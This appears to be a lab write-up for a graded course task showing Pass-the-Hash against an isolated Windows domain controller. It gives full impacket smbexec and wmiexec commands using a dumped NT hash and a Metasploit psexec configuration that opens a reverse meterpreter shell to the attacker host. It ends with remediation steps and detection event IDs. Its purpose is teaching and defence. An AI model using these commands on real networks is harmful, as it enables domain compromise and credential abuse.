# Pass-the-Hash: A Session on the DC

**Task 12**
**Technique:** T1550.002 Use Alternate Authentication Material: Pass the Hash
**Attacker:** Kali `192.168.77.2` · **DC:** ws08-dc `192.168.77.53` · **Domain:** ws08.local · **Credential used:** svc_backup NT hash (from the Task 7 DCSync)

## Overview

Every attack since Task 7 has spent the DCSync loot in a different form. Pass-the-Hash spends the NT hash directly. SMB and NTLM authentication never check the plaintext password: the challenge-response is derived from the NT hash itself, so an account's dumped hash is a working credential for any service that accepts NTLM, with no cracking step in between. This task opens a session on the DC two ways, with impacket and with Metasploit's psexec module, authenticating with `svc_backup`'s NT hash from the Task 7 dump and never with a password. Because `svc_backup` is a Domain Admin, that one hash is enough to land on the domain controller itself.

## Steps

### 1. Pass-the-Hash with impacket

impacket authenticates straight from the hash. `smbexec` opens a shell as the DC's SYSTEM account, and `wmiexec` opens one as `svc_backup` itself. Both pass the hash with `-hashes` and supply no password:

```
impacket-smbexec -hashes :8d7d16aaca4ce189e04f3155e704fafe 'ws08.local/svc_backup@192.168.77.53'
impacket-wmiexec -hashes :8d7d16aaca4ce189e04f3155e704fafe 'ws08.local/svc_backup@192.168.77.53'
```

<img width="935" height="184" alt="impacket smbexec and wmiexec opening shells on the DC with only the svc_backup NT hash" src="https://github.com/user-attachments/assets/727e43b8-2134-4704-ad3b-2b24f9a6ece5" />

`smbexec` returns a shell as `nt authority\system` and `wmiexec` as `ws08\svc_backup`. The leading colon in `-hashes :<NT>` is the empty LM half, and there is no password on either line. The only credential supplied is the dumped hash.

**Lab note:** use the user form `svc_backup@192.168.77.53` for the target. The machine form `WS08-DC$@...` breaks name resolution.

### 2. Configure the Metasploit psexec module

The same hash drives Metasploit's psexec, which connects to `ADMIN$`, drops a service binary, and starts it to deliver a meterpreter payload. The module is pointed at the DC and given the hash in place of a password:

```
use exploit/windows/smb/psexec
set RHOSTS 192.168.77.53
set SMBUser svc_backup
set SMBPass aad3b435b51404eeaad3b435b51404ee:8d7d16aaca4ce189e04f3155e704fafe
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.2
set LPORT 4444
show options
```

<img width="1180" height="861" alt="psexec module options with svc_backup and the LM:NT hash set as SMBPass" src="https://github.com/user-attachments/assets/ac3458b4-f68b-4bfb-a437-ae3266fa5196" />

`SMBPass` is the full `LM:NT` pair. The LM half `aad3b435b51404eeaad3b435b51404ee` is the empty placeholder, and the NT half `8d7d16aaca4ce189e04f3155e704fafe` is the real credential, the same hash impacket used in Step 1.

### 3. Run and confirm the session on the DC

```
run
getuid
sysinfo
```

<img width="952" height="389" alt="psexec opening a meterpreter session on the DC, getuid showing SYSTEM and sysinfo showing the domain controller" src="https://github.com/user-attachments/assets/d2ffa5d4-791d-4df0-8001-1a295c5903a3" />

`getuid` returns `NT AUTHORITY\SYSTEM` and `sysinfo` confirms the host is ws08-dc, so the hash alone produced a SYSTEM meterpreter session on the domain controller.

**Lab note:** psexec installs and starts a service, so it is loud by design. In this nested-virt lab the first `run` can time out with "Service start timed out, no session"; a second `run` opens the session. meterpreter's `execute` and extension loading can also fail on the DC here, so the interactive `shell` command is used for command execution. Both are staging quirks, not part of the technique.

## Why the hash is a password

Authentication here never involves the plaintext. For NTLM, the server issues a challenge and the client answers with a response computed from the NT hash, so proving possession of the hash is proving the credential. The NT hash is the MD4 of the account's password, and it is also the account's RC4 Kerberos key (Task 1), which is why a single dump is reusable across both NTLM services and RC4 Kerberos. One hash recovered once in Task 7 therefore opens a SYSTEM session on the DC with no password and no cracking.

Unlike a Golden Ticket, Pass-the-Hash has a kill switch. The hash is tied to the account's current password, so resetting `svc_backup`'s password invalidates it immediately. A forged ticket signed with the `krbtgt` key survives password resets and dies only on a `krbtgt` double rotation, but a real credential like this hash dies the moment the real password changes.

## Graded deliverable

**Why the NT hash is a password equivalent:** NTLM derives its challenge-response directly from the NT hash rather than from the plaintext password, so an account's dumped NT hash authenticates to any NTLM service exactly as the password would, until that password is changed. The hash itself is the MD4 of the account's password, and it doubles as the account's RC4 Kerberos key.

## Remediation

- **Disable NTLM where possible.** Kerberos-only authentication removes the hash-as-credential path that Pass-the-Hash depends on.
- **Tier administration** so a hash exposed on one tier cannot authenticate to another, which is what stops a workstation-level dump from reaching the DC.
- **Unique local admin passwords (LAPS)** so a single recovered hash does not unlock multiple machines.
- **Rotate any exposed credential.** Treat a dumped hash as a live password: reset the account's password to burn it. For `svc_backup`, a Domain Admin, that reset is urgent.
- **Detection:** psexec leaves a service install (System event 7045, or Security 4697) and `ADMIN$` access (5140/5145). Watch for NTLM network logons (4624 type 3) followed by special-privilege assignment (4672) for an account logging in from a host it never normally uses.
